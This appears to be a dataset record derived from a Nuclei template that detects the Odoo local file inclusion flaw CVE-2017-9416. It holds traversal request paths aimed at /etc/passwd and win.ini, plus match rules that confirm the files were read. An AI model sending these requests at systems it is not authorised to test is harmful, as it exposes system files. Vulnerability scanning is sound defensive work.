# Slot: 9ccb0a241dda1fb5
## Domain
security/nuclei/medium

## Invariant
Odoo 8.0/9.0/10.0 - Local File Inclusion

## Context
tags: cve2017, cve, odoo, lfi, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2017/CVE-2017-9416.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/base_import/static/c:/windows/win.ini', '{{BaseURL}}/base_import/static/etc/passwd']

## Gate
- dsl part=body values=["regex('root:.*:0:0:', body)", 'status_code == 200'] cond=and
- dsl part=body values=["contains(body, 'bit app support')", "contains(body, 'fonts')", "contains(body, 'extensions')", 'status_code == 200'] cond=and

## Embedding
6/AD9B3g+/r7/hL1/wT/9O0K+PoMBw318BAF9gbKBf/1ARML/gH5CQQK9/rwAgcEBf0P8e8I9/sOAe0PBw/PAQUG//vwBPMFDiQRDQL29PT7C/P4AQUCEAwE/OYbBez7FgD4f+8A/vcQEvnsBQcJ/QDpBPv9AvELDfkQCA0KCxMWE+39+/4ECf/9EAAC/PT4/g3oC/vw/hjfEe/zCgbzCwPz9yzn4fIfCPwJ9RT2Bf79F/kI+v3vDwH1+vb3DPT8/PMK+QL8BewkEAkS6f77+fz+8v8NGegK9wsO//v9+Z749Pny7AYI8QELB/zw9wEl7fsW//ftBhH3JQIJ5AkOAuYK+PUPGAkJA/zuEfYDAQT9+woHEw3s6/0G/wb6+PAT/wrpH/cCC/by+wz9BwEIEAACA/wKBvkQ//n6CAET+qj+FQz7Cg7z7wb6CAEA/BQIAxvs+QQw/vH+9QUAAPsJCgsJBAoGB/T2AuL+99z7/Qf3BAP2BhYTC/L2DRb2DBDn

## Metadata
- source: marked
- severity: medium
